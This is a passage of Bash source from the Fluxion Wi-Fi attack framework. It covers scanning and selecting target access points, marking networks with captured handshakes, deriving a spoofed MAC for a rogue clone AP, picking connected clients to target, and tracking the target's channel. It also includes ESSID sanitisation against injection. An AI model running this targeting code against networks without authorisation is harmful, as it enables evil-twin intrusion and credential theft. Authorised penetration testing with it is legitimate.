    interface_bands "$interface" 2>/dev/null
    local __ifBands="${InterfaceBands:-unknown}"
    local choices=()
    if [[ "$__ifBands" == *"2.4GHz"* ]]; then
      choices+=("$FLUXIONScannerChannelOptionAll (2.4GHz)")
    fi
    if [[ "$__ifBands" == *"5GHz"* ]]; then
      choices+=("$FLUXIONScannerChannelOptionAll (5GHz)")
    fi
    if [[ "$__ifBands" == *"2.4GHz"* ]] && [[ "$__ifBands" == *"5GHz"* ]]; then
      choices+=("$FLUXIONScannerChannelOptionAll (2.4GHz & 5Ghz)")
    fi
    if [ ${#choices[@]} -eq 0 ]; then
      choices+=( \
        "$FLUXIONScannerChannelOptionAll (2.4GHz)" \
        "$FLUXIONScannerChannelOptionAll (5GHz)" \
        "$FLUXIONScannerChannelOptionAll (2.4GHz & 5Ghz)" \
      )
    fi
    choices+=("$FLUXIONScannerChannelOptionSpecific" "$FLUXIONGeneralBackOption")

    io_query_choice "$FLUXIONScannerChannelQuery" choices[@]

    echo

    case "$IOQueryChoice" in
      "$FLUXIONScannerChannelOptionAll (2.4GHz)")
        fluxion_target_get_candidates $interface "" "bg";;

      "$FLUXIONScannerChannelOptionAll (5GHz)")
        fluxion_target_get_candidates $interface "" "a";;

      "$FLUXIONScannerChannelOptionAll (2.4GHz & 5Ghz)")
        fluxion_target_get_candidates $interface "" "abg";;

      "$FLUXIONScannerChannelOptionSpecific")
        fluxion_header

        echo -e "$FLUXIONVLine $FLUXIONScannerChannelQuery"
        echo
        echo -e "     $FLUXIONScannerChannelSingleTip ${CBlu}6$CClr               "
        echo -e "     $FLUXIONScannerChannelMiltipleTip ${CBlu}1-5$CClr             "
        echo -e "     $FLUXIONScannerChannelMiltipleTip ${CBlu}1,2,5-7,11$CClr      "
        echo
        echo -ne "$FLUXIONPrompt"

        local channels
        read channels

        echo

        # Determine band from EVERY channel in the list (2.4GHz<=14 => bg,
        # 5GHz>14 => a, both => abg) so mixed-band lists like "1,36" are not
        # reduced to a single band that hides the other channels.
        local band="" __ch __has24="" __has5=""
        for __ch in $(echo "$channels" | grep -oE '[0-9]+'); do
          if [ "$__ch" -le 14 ]; then __has24=1; else __has5=1; fi
        done
        if [ "$__has24" ] && [ "$__has5" ]; then band="abg"
        elif [ "$__has5" ]; then band="a"
        elif [ "$__has24" ]; then band="bg"
        fi

        fluxion_target_get_candidates $interface $channels "$band";;

      "$FLUXIONGeneralBackOption")
        return -1;;
    esac

    local scanStatus=$?

    # No access points detected: re-prompt the channel selection above.
    # (fluxion_target_get_candidates already told the user nothing found.)
    if [ "$scanStatus" -eq 4 ]; then continue; fi

    # Any other scanner error aborts target selection.
    if [ "$scanStatus" -ne 0 ]; then return 2; fi

    break
    done
  fi

  local candidatesMAC=()
  local candidatesClientsCount=()
  local candidatesChannel=()
  local candidatesSecurity=()
  local candidatesPower=()
  local candidatesQuality=()
  local candidatesESSID=()
  local candidatesColor=()
  local candidatesVendor=()
  local candidatesHandshake=()

  # Build list of BSSIDs that already have valid handshakes
  local -A existingHandshakes
  local -r handshakeDir="$FLUXIONPath/attacks/Handshake Snooper/handshakes"
  if [ -d "$handshakeDir" ]; then
    local handshakeFile
    for handshakeFile in "$handshakeDir"/*.cap; do
      if [ -f "$handshakeFile" ] && [ -s "$handshakeFile" ]; then
        # Extract BSSID from filename (format: *<BSSID>.cap)
        local filename=$(basename "$handshakeFile")
        # Match MAC address pattern at end before .cap
        if [[ "$filename" =~ ([A-F0-9]{2}:[A-F0-9]{2}:[A-F0-9]{2}:[A-F0-9]{2}:[A-F0-9]{2}:[A-F0-9]{2})\.cap$ ]]; then
          local bssid="${BASH_REMATCH[1]}"
          # Store both uppercase and lowercase versions for matching
          existingHandshakes["${bssid^^}"]=1
          existingHandshakes["${bssid,,}"]=1
        fi
      fi
    done
  fi

  # Build vendor lookup table from kismet netxml file if it exists
  local -A vendorLookup
  if [ -f "$FLUXIONWorkspacePath/dump-01.kismet.netxml" ]; then
    # Extract MAC and manuf pairs from netxml file
    # Each wireless-network block has <BSSID> followed by <manuf>
    while IFS= read -r line; do
      if [[ "$line" =~ \<BSSID\>([A-F0-9:]+)\</BSSID\> ]]; then
        local currentMAC="${BASH_REMATCH[1]}"
      elif [[ "$line" =~ \<manuf\>(.+)\</manuf\> ]] && [ -n "$currentMAC" ]; then
        local manufName="${BASH_REMATCH[1]}"
        # Decode HTML entities (e.g., &amp; -> &)
        manufName=$(echo "$manufName" | sed 's/&amp;/\&/g; s/&lt;/</g; s/&gt;/>/g; s/&quot;/"/g')
        vendorLookup["$currentMAC"]="$manufName"
        currentMAC=""
      fi
    done < "$FLUXIONWorkspacePath/dump-01.kismet.netxml"
  fi

  # Gather information from all the candidates detected.
  # TODO: Clean up this for loop using a cleaner algorithm.
  # Maybe try using array appending & [-1] for last elements.
  local filteredCount=0
  for candidateAPInfo in "${FluxionTargetCandidates[@]}"; do
    # Keep the raw line: the space-squeeze below is required for the fixed
    # numeric fields, but it also strips spaces that belong INSIDE the ESSID
    # (field 14+) - corrupting names like "coffee, shop" and desyncing the
    # field-13 byte length. The ESSID is decoded from rawAPInfo further down.
    local rawAPInfo=$candidateAPInfo
    # Strip candidate info from any extraneous spaces after commas.
    candidateAPInfo=$(echo "$candidateAPInfo" | sed -r "s/,\s*/,/g")

    local candidateMAC=$(echo "$candidateAPInfo" | cut -d , -f 1)
    
    # For Handshake Snooper: skip networks with existing handshakes
    # For other attacks: mark them but don't skip
    if [ -n "${existingHandshakes[$candidateMAC]}" ]; then
      if [ "$FluxionAttack" = "Handshake Snooper" ]; then
        ((filteredCount++))
        continue
      fi
    fi

    local i=${#candidatesMAC[@]}

    candidatesMAC[i]="$candidateMAC"
    
    # Look up vendor from kismet netxml file first, fallback to macchanger
    if [ -n "${vendorLookup[${candidatesMAC[i]}]}" ]; then
      local vendor="${vendorLookup[${candidatesMAC[i]}]}"
      # Don't show "Unknown" vendors - leave empty instead
      if [ "$vendor" != "Unknown" ]; then
        candidatesVendor[i]="$vendor"
      else
        candidatesVendor[i]=""
      fi
    else
      # Fallback to macchanger OUI lookup
      local makerID=${candidatesMAC[i]:0:8}
      candidatesVendor[i]=$(
        macchanger -l 2>/dev/null |
        grep -i "${makerID,,}" |
        cut -d ' ' -f 5- |
        head -n 1
      )
      # Leave empty if no vendor found (don't show "Unknown")
    fi
    candidatesClientsCount[i]=$(
      echo "${FluxionTargetCandidatesClients[@]}" |
      grep -c "${candidatesMAC[i]}"
    )
    local __ch=$(echo "$candidateAPInfo" | cut -d , -f 4 | tr -d ' ')
    if [ "$__ch" -ge 52 -a "$__ch" -le 64 ] 2>/dev/null || \
       [ "$__ch" -ge 100 -a "$__ch" -le 144 ] 2>/dev/null; then
      candidatesChannel[i]="${__ch}!"
    else
      candidatesChannel[i]="$__ch"
    fi
    candidatesSecurity[i]=$(echo "$candidateAPInfo" | cut -d , -f 6)
    candidatesPower[i]=$(echo "$candidateAPInfo" | cut -d , -f 9)
    candidatesColor[i]=$(
      [ ${candidatesClientsCount[i]} -gt 0 ] && echo $CGrn || echo $CClr
    )

    # Decode backslash escapes (e.g. \xNN for non-ASCII bytes) in the ESSID.
    # The ESSID is broadcast by any nearby access point, so it must be
    # treated strictly as data: never pass it through eval or $'...'.
    # airodump-ng writes the byte length in field 13 and the ESSID as the
    # remainder after field 13.  It does not quote commas in printable SSIDs,
    # so `cut -f 14` truncates a valid name such as "coffee,shop".  The byte
    # length also distinguishes a literal "\\x41" (written raw) from an
    # escaped non-printable byte (whose CSV spelling is longer than its
    # declared length).
    local essidLength=$(echo "$candidateAPInfo" | cut -d , -f 13)
    # Take the ESSID remainder from the RAW line so embedded commas/spaces are
    # preserved and stay aligned with the field-13 byte length.
    local essidRemainder=$rawAPInfo
    local essidField=0
    for ((essidField = 1; essidField <= 13; essidField++)); do
      essidRemainder=${essidRemainder#*,}
    done
    # Drop only airodump's single padding space after the 13th comma; leading
    # or internal spaces beyond that belong to the ESSID itself.
    essidRemainder=${essidRemainder# }
    local LC_ALL=C
    local sanitizedESSID=${essidRemainder:0:essidLength}
    if [ "${essidRemainder:essidLength:1}" != ',' ]; then
      # The escapes are newline, carriage return, tab, hex byte, or a
      # backslash before a printable character. Decode exactly essidLength
      # bytes so the following CSV key field is never consumed. A printable ESSID, including a literal "\\x41", took the
      # branch above because its field separator occurs at essidLength.
      local escapedOffset=0 decodedLength=0 escapedByte=""
      local essidRemainderLength=${#essidRemainder}
      sanitizedESSID=""
      # Stop once the declared byte count is decoded OR the available bytes run
      # out. A cloaked/hidden AP can advertise an ID-length (CSV field 13) that
      # is larger than the bytes actually present in the ESSID field; without
      # the second bound the loop reads past the end, where every slice is
      # empty, decodedLength never advances, and it spins forever (issue #1259).
      # escapedOffset strictly increases each iteration, so this guarantees
      # termination without changing the result for a well-formed ESSID.
      while [ "$decodedLength" -lt "$essidLength" ] &&
        [ "$escapedOffset" -lt "$essidRemainderLength" ]; do
        if [ "${essidRemainder:escapedOffset:1}" = $'\\' ]; then
          case "${essidRemainder:escapedOffset + 1:1}" in
            n) escapedByte=$'\n'; ((escapedOffset += 2));;
            r) escapedByte=$'\r'; ((escapedOffset += 2));;
            t) escapedByte=$'\t'; ((escapedOffset += 2));;
            x)
              printf -v escapedByte '%b' "${essidRemainder:escapedOffset:4}"
              ((escapedOffset += 4));;
            *) escapedByte=${essidRemainder:escapedOffset + 1:1}; ((escapedOffset += 2));;
          esac
        else
          escapedByte=${essidRemainder:escapedOffset:1}
          ((escapedOffset++))
        fi
        sanitizedESSID+=$escapedByte
        ((decodedLength += ${#escapedByte}))
      done
    fi
    candidatesESSID[i]=$sanitizedESSID
    # airodump-ng may serialize non-printable bytes as escapes. Never let
    # decoded control characters through: they'd split line-based files
    # (hostapd.conf, saved attack settings) and inject terminal sequences.
    candidatesESSID[i]=${candidatesESSID[i]//[[:cntrl:]]/?}
    
    # Mark networks with existing handshakes with asterisk
    if [ "$FluxionAttack" != "Handshake Snooper" ] && [ -n "${existingHandshakes[$candidateMAC]}" ]; then
      candidatesHandshake[i]="*"
    else
      candidatesHandshake[i]=" "
    fi

    local power=${candidatesPower[i]}
    if [ $power -eq -1 ]; then
      # airodump-ng's man page says -1 means unsupported value.
      candidatesQuality[i]="??"
    elif [ $power -le $FLUXIONNoiseFloor ]; then
      candidatesQuality[i]=0
    elif [ $power -gt $FLUXIONNoiseCeiling ]; then
      candidatesQuality[i]=100
    else
      # Bash doesn't support floating point division, work around it...
      # Q = ((P - F) / (C - F)); Q-quality, P-power, F-floor, C-Ceiling.
      candidatesQuality[i]=$(( \
        (${candidatesPower[i]} * 10 - $FLUXIONNoiseFloor * 10) / \
        (($FLUXIONNoiseCeiling - $FLUXIONNoiseFloor) / 10) \
      ))
    fi
  done

  # Check if all networks were filtered out
  if [ ${#candidatesMAC[@]} -eq 0 ]; then
    local emptyMessage=""
    if [ $filteredCount -gt 0 ]; then
      emptyMessage="${CYel}All $filteredCount network(s) on this channel have existing handshakes.$CClr\n"
      emptyMessage+="${CYel}Please scan a different channel or delete existing handshakes.$CClr\n\n"
    else
      emptyMessage="${CRed}No networks found on this channel.$CClr\n\n"
    fi

    local choices=("$FLUXIONGeneralBackOption")
    io_query_choice "$emptyMessage" choices[@]
    return 1
  fi

  format_center_literals "WIFI LIST"
  local headerTitle="$FormatCenterLiterals\n\n"

  # Add notice if networks were filtered
  if [ $filteredCount -gt 0 ]; then
    headerTitle+="${CBRed}Note: $filteredCount network(s) with existing handshakes were filtered$CClr\n\n"
  fi

  # Add DFS legend if any candidate is on a DFS channel
  local __hasDFS=""
  local __chk
  for __chk in "${candidatesChannel[@]}"; do
    if [[ "$__chk" == *"!" ]]; then __hasDFS=1; break; fi
  done
  if [ "$__hasDFS" ]; then
    headerTitle+="${CYel}! = DFS channel (rogue AP may require a non-DFS fallback)$CClr\n\n"
  fi

  local __essidMaxLen=5
  local __essidEntry
  for __essidEntry in "${candidatesESSID[@]}"; do
    [ ${#__essidEntry} -gt $__essidMaxLen ] && __essidMaxLen=${#__essidEntry}
  done
  local __vendorMaxLen=6
  local __vendorEntry
  for __vendorEntry in "${candidatesVendor[@]}"; do
    [ ${#__vendorEntry} -gt $__vendorMaxLen ] && __vendorMaxLen=${#__vendorEntry}
  done

  local -r headerFields=$(
    printf "$CRed[$CSYel ** $CClr$CRed]$CClr %2s %-${__essidMaxLen}s %4s %3s %3s %4s %-8s %-17s %-${__vendorMaxLen}s\n" \
      "HS" "ESSID" "QLTY" "PWR" "STA" "CH" "SECURITY" "BSSID" "VENDOR"
  )

  local -r __dataFormat="$CRed[$CSYel%03d$CClr$CRed]%b  %2s %-${__essidMaxLen}.${__essidMaxLen}s %3s%% %3s %3d %4s %-8.8s %-17s %-${__vendorMaxLen}.${__vendorMaxLen}s\n"
  FormatApplyAutosize="$__dataFormat"

  if [ "$FLUXIONAuto" ]; then
    # Auto mode: select target matching -b/-e flags, or first available.
    local autoTargetIndex=0
    if [ "$FluxionTargetMAC" ] || [ "$FluxionTargetSSID" ]; then
      local ti
      for ti in "${!candidatesMAC[@]}"; do
        if [ "$FluxionTargetMAC" ] && \
          [ "${candidatesMAC[ti],,}" = "${FluxionTargetMAC,,}" ]; then
          autoTargetIndex=$ti; break
        fi
        if [ "$FluxionTargetSSID" ] && \
          [ "${candidatesESSID[ti]}" = "$FluxionTargetSSID" ]; then
          autoTargetIndex=$ti; break
        fi
      done
    fi

    FluxionTargetMAC=${candidatesMAC[$autoTargetIndex]}
    FluxionTargetSSID=${candidatesESSID[$autoTargetIndex]}
    FluxionTargetChannel=${candidatesChannel[$autoTargetIndex]//!/}
    fluxion_status "TARGET_SELECTED ssid=$FluxionTargetSSID bssid=$FluxionTargetMAC channel=$FluxionTargetChannel"
  else
    io_query_format_fields "$headerTitle$headerFields" \
     "$FormatApplyAutosize" \
      candidatesColor[@] \
      candidatesHandshake[@] \
      candidatesESSID[@] \
      candidatesQuality[@] \
      candidatesPower[@] \
      candidatesClientsCount[@] \
      candidatesChannel[@] \
      candidatesSecurity[@] \
      candidatesMAC[@] \
      candidatesVendor[@]

    echo

    FluxionTargetMAC=${IOQueryFormatFields[8]}
    FluxionTargetSSID=${IOQueryFormatFields[2]}
    FluxionTargetChannel=${IOQueryFormatFields[6]//!/}
  fi

  if [ "$FLUXIONAuto" ]; then
    FluxionTargetEncryption=${candidatesSecurity[$autoTargetIndex]}
    FluxionTargetMaker=${candidatesVendor[$autoTargetIndex]}
  else
    FluxionTargetEncryption=${IOQueryFormatFields[7]}
    # Get vendor from the selection (IOQueryFormatFields[9] is the vendor column)
    FluxionTargetMaker=${IOQueryFormatFields[9]}
  fi

  # Cleanup airodump-ng output files after vendor lookup is complete
  sandbox_remove_workfile "$FLUXIONWorkspacePath/dump*"

  FluxionTargetMakerID=${FluxionTargetMAC:0:8}
  
  # If vendor wasn't found in kismet/list, fallback to macchanger lookup
  if [ -z "$FluxionTargetMaker" ]; then
    FluxionTargetMaker=$(
      macchanger -l |
      grep ${FluxionTargetMakerID,,} 2>> $FLUXIONOutputDevice |
      cut -d ' ' -f 5-
    )
  fi

  # Vendor (OUI/macchanger DB) and encryption (airodump-ng privacy tokens) are
  # not attacker free-text, but both are later embedded into generated, double-
  # quoted authenticator-script source. Strip the few shell-dangerous bytes that
  # never occur in a legitimate vendor name or privacy token, so neither can
  # ever break out of that context (defense in depth; cf GHSA-j9qq-2phv-jr9w).
  FluxionTargetMaker=$(fluxion_target_scrub_display_field "$FluxionTargetMaker")
  FluxionTargetEncryption=$(fluxion_target_scrub_display_field "$FluxionTargetEncryption")

  FluxionTargetSSIDClean=$(fluxion_target_normalize_SSID)

  # We'll change a single hex digit from the target AP's MAC address.
  # This new MAC address will be used as the rogue AP's MAC address.
  local -r rogueMACHex=$(printf %02X $((0x${FluxionTargetMAC:13:1} + 1)))
  FluxionTargetRogueMAC="${FluxionTargetMAC::13}${rogueMACHex:1:1}${FluxionTargetMAC:14:4}"
}

fluxion_target_normalize_SSID() {
  # Sanitize network ESSID to make it safe for use in file names and in
  # generated scripts. The ESSID is chosen by whoever runs the access point,
  # so anything other than [A-Za-z0-9_-] (including shell metacharacters and
  # non-ASCII bytes) is replaced with '_'.
  printf '%s\n' "$FluxionTargetSSID" | LC_ALL=C sed -r 's/[^A-Za-z0-9_-]+/_/g'
}

# Remove bytes that could break out of a double-quoted shell context or inject
# terminal escapes from a scan-derived display field (vendor, encryption). These
# bytes never occur in a legitimate OUI vendor name or airodump privacy token,
# so stripping them does not alter normal output.
fluxion_target_scrub_display_field() {
  # Force a UTF-8 locale so [[:cntrl:]] also matches multibyte C1 controls
  # (e.g. U+0085), which a pure-C locale would treat as plain high bytes.
  local value=$1 char LC_ALL=C.UTF-8
  for char in '$' '`' '"' '\'; do
    value=${value//"$char"/}
  done
  printf '%s' "${value//[[:cntrl:]]/}"
}

fluxion_target_show() {
  format_apply_autosize "%*s$CBlu%7s$CClr: %-32s%*s\n"

  local colorlessFormat="$FormatApplyAutosize"

  # Render the value colours to real control bytes once, from the trusted colour
  # constants, so every scan-derived field (ESSID, encryption, vendor) can be
  # printed with %s as literal data and can never interpret backslash escapes of
  # its own into terminal control sequences (cf GHSA-j9qq-2phv-jr9w). Previously
  # the BSSID row used a %b format, which decoded escapes in the vendor string.
  local cYel cClr
  cYel=$(printf '%b' "$CYel")
  cClr=$(printf '%b' "$CClr")

  printf "$colorlessFormat" "" "ESSID" "\"${FluxionTargetSSID:-[N/A]}\" / ${FluxionTargetEncryption:-[N/A]}" ""
  printf "$colorlessFormat" "" "Channel" " ${FluxionTargetChannel:-[N/A]}" ""
  printf "$colorlessFormat" "" "BSSID" " ${FluxionTargetMAC:-[N/A]} (${cYel}${FluxionTargetMaker:-[N/A]}${cClr})" ""

  echo
}


fluxion_target_scan_clients() {
  local -r interface=$1
  local -r bssid=$2
  local -r channel=$3

  FluxionTargetClientsMAC=()
  FluxionTargetClientsPower=()
  FluxionTargetClientsVendor=()

  if [ ! "$interface" ] || ! interface_is_wireless "$interface"; then return 1; fi
  if [ ! "$bssid" ] || [ ! "$channel" ]; then return 1; fi

  local currentMode=$(iw dev "$interface" info 2>/dev/null | grep -oP 'type \K\w+')
  if [ "$currentMode" != "monitor" ]; then
    interface_set_mode "$interface" monitor &>> $FLUXIONOutputDevice
    sleep 1
  fi

  sandbox_remove_workfile "$FLUXIONWorkspacePath/clientdump*"

  local -r scanCmd="airodump-ng -a --bssid $bssid -c $channel -w \"$FLUXIONWorkspacePath/clientdump\" $interface"

  if [ "$FLUXIONAuto" ]; then
    local scannerPID
    fluxion_window_open scannerPID "$FLUXIONClientScannerHeader" \
      "$TOPLEFTBIG" "#000000" "#FFFFFF" "$scanCmd"
    sleep "$FLUXIONScanTime"
    fluxion_window_close scannerPID
    sleep 1
  else
    if ! fluxion_window_open "" "$FLUXIONClientScannerHeader" \
      "$TOPLEFTBIG" "#000000" "#FFFFFF" "$scanCmd" 2>> $FLUXIONOutputDevice; then
      echo -e "$FLUXIONVLine$CRed $FLUXIONGeneralXTermFailureError"
      sleep 3
      return 2
    fi
  fi

  if [ ! -f "$FLUXIONWorkspacePath/clientdump-01.csv" ]; then
    sandbox_remove_workfile "$FLUXIONWorkspacePath/clientdump*"
    return 3
  fi

  local -r matchMAC="([A-F0-9][A-F0-9]:)+[A-F0-9][A-F0-9]"
  local stationMAC stationPower
  while IFS=, read -r stationMAC stationPower; do
    [ "$stationMAC" ] || continue
    local i=${#FluxionTargetClientsMAC[@]}
    FluxionTargetClientsMAC[i]="$stationMAC"
    FluxionTargetClientsPower[i]="$stationPower"
    local makerID=${stationMAC:0:8}
    FluxionTargetClientsVendor[i]=$(
      macchanger -l 2>/dev/null |
      grep -i "${makerID,,}" |
      cut -d ' ' -f 5- |
      head -n 1
    )
  done < <(
    awk -F, -v bssid="${bssid^^}" '
      {
        mac = $1; power = $4; associated = $6;
        gsub(/ /, "", mac); gsub(/ /, "", power); gsub(/ /, "", associated);
        if (length(mac) == 17 && mac ~ /'"$matchMAC"'/ && toupper(associated) == bssid)
          print mac "," power;
      }' "$FLUXIONWorkspacePath/clientdump-01.csv"
  )

  sandbox_remove_workfile "$FLUXIONWorkspacePath/clientdump*"

  FluxionTargetClientsScanned="${bssid^^}:$channel"

  if [ ${#FluxionTargetClientsMAC[@]} -eq 0 ]; then return 4; fi
}

fluxion_target_select_clients() {
  local -r resultVar=$1
  local -r broadcastCapable=${2:-1}
  printf -v "$resultVar" '%s' ""

  local allOption="$FLUXIONTargetClientsAllOption"
  local bulkOption bulkToken
  if [ "$broadcastCapable" = "1" ]; then
    bulkOption="$FLUXIONTargetClientsBroadcastOption"
    bulkToken="broadcast"
  else
    allOption="$FLUXIONTargetClientsAllLiveOption"
    bulkOption="$allOption"
    bulkToken="all"
  fi

  local -r clientCount=${#FluxionTargetClientsMAC[@]}
  if [ $clientCount -eq 0 ]; then
    fluxion_header

    echo -e "$FLUXIONVLine $FLUXIONTargetClientsDetectedNothingNotice"
    echo

    local noClientChoices=(
      "$bulkOption"
      "$FLUXIONGeneralBackOption"
    )
    io_query_choice "" noClientChoices[@]

    if [ "$IOQueryChoice" = "$FLUXIONGeneralBackOption" ]; then
      return 1
    fi

    printf -v "$resultVar" '%s' "$bulkToken"
    return 0
  fi

  fluxion_header

  echo -e "$FLUXIONVLine $FLUXIONTargetClientsListNotice"
  echo

  local i
  for i in "${!FluxionTargetClientsMAC[@]}"; do
    printf "    $CRed[$CSYel%03d$CClr$CRed]$CClr %4s dBm  %-17s  %s\n" \
      "$((i + 1))" \
      "${FluxionTargetClientsPower[i]}" \
      "${FluxionTargetClientsMAC[i]}" \
      "${FluxionTargetClientsVendor[i]}"
  done
  echo
  printf "    $CRed[$CSYel%3s$CClr$CRed]$CClr %s\n" "a" "$allOption"
  if [ "$broadcastCapable" = "1" ]; then
    printf "    $CRed[$CSYel%3s$CClr$CRed]$CClr %s\n" "*" "$FLUXIONTargetClientsBroadcastOption"
  fi
  printf "    $CRed[$CSYel%3s$CClr$CRed]$CClr %b\n" "0" "$FLUXIONGeneralBackOption"
  echo

  local query="$FLUXIONTargetClientsQuery"
  if [ "$broadcastCapable" != "1" ]; then
    query="$FLUXIONTargetClientsDirectedQuery"
  fi

  local selection
  while true; do
    echo -ne "$FLUXIONVLine $query\n$IOUtilsPrompt"
    read selection

    if [ "$selection" = "0" ]; then
      return 1
    fi

    if [ -z "$selection" ] || [ "$selection" = "a" ] || [ "$selection" = "A" ]; then
      printf -v "$resultVar" '%s' "all"
      return 0
    fi

    if [ "$selection" = "*" ] && [ "$broadcastCapable" = "1" ]; then
      printf -v "$resultVar" '%s' "broadcast"
      return 0
    fi

    local valid=1
    local token
    local macList=""
    for token in ${selection//,/ }; do
      if ! [[ "$token" =~ ^[0-9]+$ ]] ||
        [ "$token" -lt 1 ] || [ "$token" -gt $clientCount ]; then
        valid=0
        break
      fi
      macList+="${FluxionTargetClientsMAC[$((token - 1))]} "
    done

    if [ $valid -eq 1 ] && [ "$macList" ]; then
      printf -v "$resultVar" '%s' "${macList% }"
      return 0
    fi
  done
}
fluxion_target_tracker_daemon() {
  if [ ! "$1" ]; then return 1; fi # Assure we've got fluxion's PID.

  readonly fluxionPID=$1
  readonly monitorTimeout=10 # In seconds.
  readonly capturePath="$FLUXIONWorkspacePath/tracker_capture"

  echo "[T-Tracker] === DAEMON STARTED ===" >> $FLUXIONOutputDevice
  echo "[T-Tracker] Fluxion PID: $fluxionPID" >> $FLUXIONOutputDevice
  echo "[T-Tracker] Tracker Interface: $FluxionTargetTrackerInterface" >> $FLUXIONOutputDevice
  echo "[T-Tracker] Target MAC: $FluxionTargetMAC" >> $FLUXIONOutputDevice
  echo "[T-Tracker] Target SSID: $FluxionTargetSSID" >> $FLUXIONOutputDevice
  echo "[T-Tracker] Current Channel: $FluxionTargetChannel" >> $FLUXIONOutputDevice

  if [ \
    -z "$FluxionTargetMAC" -o \
    -z "$FluxionTargetSSID" -o \
    -z "$FluxionTargetChannel" ]; then
    echo "[T-Tracker] ERROR: Missing target info, aborting." >> $FLUXIONOutputDevice
    return 2 # If we're missing target information, we can't track properly.
  fi

  local apPresent=1 # 1 = AP visible, 0 = AP not visible.

  while true; do
    echo "[T-Tracker] Scanning all channels for $monitorTimeout seconds..." >> $FLUXIONOutputDevice
    # Use --band abg to scan all 2.4GHz and 5GHz channels to detect channel hopping
    # Redirect stdin from /dev/null to prevent SIGTTIN stopping the background process
    timeout $monitorTimeout airodump-ng --band abg -aw "$capturePath" \
      -d "$FluxionTargetMAC" $FluxionTargetTrackerInterface </dev/null &>/dev/null
    local error=$? # Catch the returned status error code.

    echo "[T-Tracker] airodump-ng exited with code: $error" >> $FLUXIONOutputDevice

    # Exit code 124 means timeout expired (expected), 143 means SIGTERM (also from timeout)
    # Only abort on unexpected errors (not 0, 124, or 143)
    if [ $error -ne 0 ] && [ $error -ne 124 ] && [ $error -ne 143 ]; then
      echo -e "[T-Tracker] ${CRed}Error:$CClr Operation aborted (code: $error)!" >> $FLUXIONOutputDevice
      break
    fi

    local targetInfo=$(head -n 3 "$capturePath-01.csv" 2>/dev/null | tail -n 1)
    sandbox_remove_workfile "$capturePath-*"

    local targetChannel=$(
      echo "$targetInfo" | awk -F, '{gsub(/ /, "", $4); print $4}'
    )

    echo "[T-Tracker] Raw info: $targetInfo" >> $FLUXIONOutputDevice
    echo "[T-Tracker] Detected channel: '$targetChannel' (expected: '$FluxionTargetChannel')" >> $FLUXIONOutputDevice

    # Detect presence/absence transitions and signal the parent.
    if [ -z "$targetChannel" ] || [ "$targetChannel" = "-1" ]; then
      echo "[T-Tracker] Target not found or channel invalid, retrying..." >> $FLUXIONOutputDevice
      if [ $apPresent -ne 0 ]; then
        apPresent=0
        echo "[T-Tracker] AP disappeared — signalling pause." >> $FLUXIONOutputDevice
        kill -SIGUSR1 $fluxionPID 2>/dev/null
      fi
      continue
    fi

    # AP is visible — signal resume if it was previously absent.
    if [ $apPresent -eq 0 ]; then
      apPresent=1
      echo "[T-Tracker] AP reappeared — signalling resume." >> $FLUXIONOutputDevice
      kill -SIGUSR2 $fluxionPID 2>/dev/null
    fi

    if [ "$targetChannel" -ne "$FluxionTargetChannel" ] 2>/dev/null; then
      echo "[T-Tracker] !!! CHANNEL CHANGE DETECTED: $FluxionTargetChannel -> $targetChannel !!!" >> $FLUXIONOutputDevice
      FluxionTargetChannel=$targetChannel
      break
    fi

    echo "[T-Tracker] Channel unchanged, continuing to monitor..." >> $FLUXIONOutputDevice

    # NOTE: We might also want to check for SSID changes here, assuming the only
    # thing that remains constant is the MAC address. The problem with that is
    # that airodump-ng has some serious problems with unicode, apparently.
    # Try feeding it an access point with Chinese characters and check the .csv.
  done

  # Save/overwrite the new target information to the workspace for retrival.
  echo "$FluxionTargetMAC" > "$FLUXIONWorkspacePath/target_info.txt"
  echo "$FluxionTargetSSID" >> "$FLUXIONWorkspacePath/target_info.txt"
  echo "$FluxionTargetChannel" >> "$FLUXIONWorkspacePath/target_info.txt"

  # NOTICE: Using different signals for different things is a BAD idea.
  # We should use a single signal, SIGINT, to handle different situations.
  kill -s SIGALRM $fluxionPID # Signal fluxion a change was detected.

  sandbox_remove_workfile "$capturePath-*"
}

fluxion_target_tracker_stop() {
  if [ ! "$FluxionTargetTrackerDaemonPID" ]; then return 1; fi
  kill -s SIGABRT $FluxionTargetTrackerDaemonPID &> /dev/null
  FluxionTargetTrackerDaemonPID=""
}

fluxion_target_tracker_start() {
  if [ ! "$FluxionTargetTrackerInterface" ]; then
    return 1
  fi

  fluxion_target_tracker_daemon $$ &>> $FLUXIONOutputDevice &
  FluxionTargetTrackerDaemonPID=$!
}

fluxion_target_unset_tracker() {
  if [ ! "$FluxionTargetTrackerInterface" ]; then return 1; fi

  # Deallocate the interface from FluxionInterfaces so it can be reused.
  fluxion_deallocate_interface "$FluxionTargetTrackerInterface" 2>/dev/null

  FluxionTargetTrackerInterface=""
}

fluxion_target_set_tracker() {
  if [ "$FluxionTargetTrackerInterface" ]; then
    echo "Tracker interface already set, skipping." >> $FLUXIONOutputDevice
    return 0
  fi

  # Check if attack provides tracking interfaces, get & set one.
  if ! type -t attack_tracking_interfaces &> /dev/null; then
    echo "Tracker DOES NOT have interfaces available!" >> $FLUXIONOutputDevice
    return 1
  fi

  if [ "$FluxionTargetTrackerInterface" == "" ]; then
    echo "Running get interface (tracker)." >> $FLUXIONOutputDevice
    if [ "$FLUXIONAuto" ]; then
      if [ "$FLUXIONTrackerInterface" ]; then
        FluxionInterfaceSelected="$FLUXIONTrackerInterface"
      else
        # Auto mode: skip tracker unless --tracker-interface is specified.
        FluxionTargetTrackerInterface=""
        return 0
      fi
    else
      local -r interfaceQuery=$FLUXIONTargetTrackerInterfaceQuery
      local -r interfaceQueryTip=$FLUXIONTargetTrackerInterfaceQueryTip
      local -r interfaceQueryTip2=$FLUXIONTargetTrackerInterfaceQueryTip2
      if ! fluxion_get_interface attack_tracking_interfaces \
        "$interfaceQuery\n$FLUXIONVLine $interfaceQueryTip\n$FLUXIONVLine $interfaceQueryTip2"; then
        echo "Failed to get tracker interface!" >> $FLUXIONOutputDevice
        return 2
      fi
    fi
    local selectedInterface=$FluxionInterfaceSelected
  else
    # Assume user passed one via the command line and move on.
    # If none was given we'll take care of that case below.
    local selectedInterface=$FluxionTargetTrackerInterface
    echo "Tracker interface passed via command line!" >> $FLUXIONOutputDevice
  fi

  # If user skipped a tracker interface, move on.
  if [ ! "$selectedInterface" ]; then
    fluxion_target_unset_tracker
    return 0
  fi

  # Guard the CLI/auto path: an interface supplied via --tracker-interface
  # bypasses the interactive candidate filter (attack_tracking_interfaces),
  # so verify it can see the target's current band. Otherwise the tracker
